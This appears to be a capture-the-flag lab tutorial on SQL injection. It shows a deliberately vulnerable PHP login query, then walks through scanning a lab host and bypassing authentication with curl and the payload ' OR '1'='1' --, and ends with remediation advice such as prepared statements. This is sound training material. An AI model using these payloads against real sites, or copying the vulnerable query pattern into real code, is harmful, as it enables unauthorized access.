# SQL Injection Basics

## Introduction

SQL injection (SQLi) is one of the most common and dangerous web application vulnerabilities. It allows attackers to interfere with the queries that an application makes to its database. In this room, you'll learn the fundamentals of SQL injection through a realistic login bypass scenario.

## What is SQL Injection?

SQL injection occurs when user input is directly concatenated into a SQL query without proper sanitization or parameterization. Consider this vulnerable PHP code:

```php
$query = "SELECT * FROM users WHERE username = '" . $_POST['username'] . "' AND password = '" . $_POST['password'] . "'";
$result = mysqli_query($conn, $query);
```

If a user enters `' OR '1'='1` as the username, the query becomes:

```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = 'anything'
```

Since `'1'='1'` is always true, the query returns all users, bypassing authentication.

## Types of SQL Injection

### In-band SQLi (Classic)
- **Union-based**: Uses UNION SELECT to combine results from injected queries
- **Error-based**: Extracts data from database error messages

### Blind SQLi
- **Boolean-based**: Infers data from true/false responses
- **Time-based**: Uses SLEEP() or WAITFOR to infer data from response times

### Out-of-band SQLi
- Uses DNS or HTTP requests to exfiltrate data

## Exercise

### Step 1: Reconnaissance

First, let's discover what's running on the target machine:

```
nmap 10.10.10.10
```

You should see port 80 (HTTP) open. This means there's a web server running.

### Step 2: Explore the Application

Fetch the homepage to understand the application:

```
curl http://10.10.10.10/
```

Look for links in the HTML response. There should be a login page.

### Step 3: Examine the Login Page

Fetch the login page to see the form structure:

```
curl http://10.10.10.10/login
```

Notice the form fields — there's a `username` and `password` field.

### Step 4: Test for SQL Injection

Try entering a single quote in the username field via the API:

```
curl -X POST http://10.10.10.10/login -d "username=admin'&password=anything"
```

If you get a database error, the application is vulnerable.

### Step 5: Bypass Authentication

Now use a classic SQL injection payload:

```
curl -X POST http://10.10.10.10/login -d "username=' OR '1'='1' --&password=anything"
```

This works because:
1. `' OR '1'='1'` makes the WHERE clause always true
2. `--` comments out the rest of the query (the password check)

The application should now grant you admin access.

### Step 6: Capture the Flag

After successful login, look for the flag in the response or use the terminal:

```
cat /home/admin/flag.txt
```

## Remediation

### How to Prevent SQL Injection

1. **Use Parameterized Queries (Prepared Statements)**
   ```php
   $stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
   $stmt->execute([$_POST['username'], $_POST['password']]);
   ```

2. **Use ORM Libraries**
   - SQLAlchemy (Python)
   - Hibernate (Java)
   - Entity Framework (.NET)

3. **Input Validation**
   - Whitelist allowed characters
   - Validate input length and type
   - Use regular expressions for structured input

4. **Least Privilege**
   - Database accounts should have minimal permissions
   - Never use root/admin accounts for web applications

5. **Stored Procedures**
   - Use stored procedures instead of dynamic SQL
   - But ensure they're also parameterized

## Summary

In this room you learned:
- SQL injection occurs when user input is concatenated into queries
- A single quote can break out of string context
- `OR '1'='1'` makes conditions always true
- `--` comments out the rest of the query
- Parameterized queries are the primary defense
- Always validate and sanitize user input

## References

- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- PortSwigger SQL Injection: https://portswigger.net/web-security/sql-injection
- SQLi Cheat Sheet: https://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet
